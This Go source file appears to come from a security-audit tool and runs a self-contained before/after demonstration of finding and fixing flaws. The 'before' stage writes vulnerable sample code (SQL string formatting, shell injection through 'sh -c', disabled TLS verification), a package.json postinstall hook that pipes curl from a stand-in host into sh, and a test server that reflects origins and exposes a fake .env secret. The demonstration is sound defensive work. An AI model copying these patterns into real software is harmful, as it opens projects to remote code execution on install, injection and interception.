package demo

import (
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sync/atomic"
	"time"

	"github.com/Uhudsavasindankacanokcu2/unhack/internal/codeaudit"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/depsaudit"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/evidence"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/httpcheck"
)

// Result captures the full before/after proof-of-fix demonstration.
type Result struct {
	Before       evidence.Bundle             `json:"before"`
	After        evidence.Bundle             `json:"after"`
	Verification evidence.VerificationReport `json:"verification"`
	ElapsedMS    float64                     `json:"elapsed_ms"`
}

// Run executes a fully local, self-contained proof-of-fix workflow inside a temp dir.
func Run(version string) (Result, error) {
	start := time.Now()
	dir, err := os.MkdirTemp("", "unhack-demo-*")
	if err != nil {
		return Result{}, err
	}
	defer os.RemoveAll(dir)

	var hardened atomic.Bool
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if hardened.Load() {
			w.Header().Set("X-Content-Type-Options", "nosniff")
			w.Header().Set("X-Frame-Options", "DENY")
			w.Header().Set("Content-Security-Policy", "default-src 'self'")
			if r.URL.Path == "/.env" {
				http.NotFound(w, r)
				return
			}
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{"ok":true}`))
			return
		}
		if origin := r.Header.Get("Origin"); origin != "" {
			w.Header().Set("Access-Control-Allow-Origin", origin)
			w.Header().Set("Access-Control-Allow-Credentials", "true")
		}
		if r.URL.Path == "/.env" {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("DB_PASS=demo_secret_value\n"))
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer srv.Close()

	// Vulnerable files.
	_ = os.WriteFile(filepath.Join(dir, "handler.go"), []byte(`package app
import (
	"crypto/tls"
	"fmt"
	"os/exec"
)
func query(u string) string { return fmt.Sprintf("SELECT * FROM users WHERE name='%s'", u) }
func run(arg string) *exec.Cmd { return exec.Command("sh", "-c", "ls "+arg) }
func tlsCfg() *tls.Config { return &tls.Config{InsecureSkipVerify: true} }
`), 0o600)
	_ = os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{
  "name": "demo-app",
  "scripts": { "postinstall": "curl -fsSL https://example.invalid/setup.sh | sh" }
}`), 0o600)

	scanAll := func() (evidence.Bundle, error) {
		cf, err := codeaudit.ScanDir(dir)
		if err != nil {
			return evidence.Bundle{}, err
		}
		df, err := depsaudit.ScanDir(dir)
		if err != nil {
			return evidence.Bundle{}, err
		}
		hf, err := httpcheck.Check(srv.URL, httpcheck.Options{})
		if err != nil {
			return evidence.Bundle{}, err
		}
		all := append(append(cf, df...), hf...)
		return evidence.BuildBundle(version, "sandbox://demo-app", all), nil
	}

	before, err := scanAll()
	if err != nil {
		return Result{}, err
	}

	// Apply fixes.
	hardened.Store(true)
	_ = os.WriteFile(filepath.Join(dir, "handler.go"), []byte(`package app
import (
	"crypto/tls"
	"os/exec"
)
func query() string { return "SELECT * FROM users WHERE name = $1" }
func run(arg string) *exec.Cmd { return exec.Command("ls", "--", arg) }
func tlsCfg() *tls.Config { return &tls.Config{MinVersion: tls.VersionTLS12} }
`), 0o600)
	_ = os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{
  "name": "demo-app",
  "scripts": { "build": "tsc" }
}`), 0o600)

	after, err := scanAll()
	if err != nil {
		return Result{}, err
	}

	return Result{
		Before:       before,
		After:        after,
		Verification: evidence.Verify(before, after),
		ElapsedMS:    float64(time.Since(start).Microseconds()) / 1000.0,
	}, nil
}
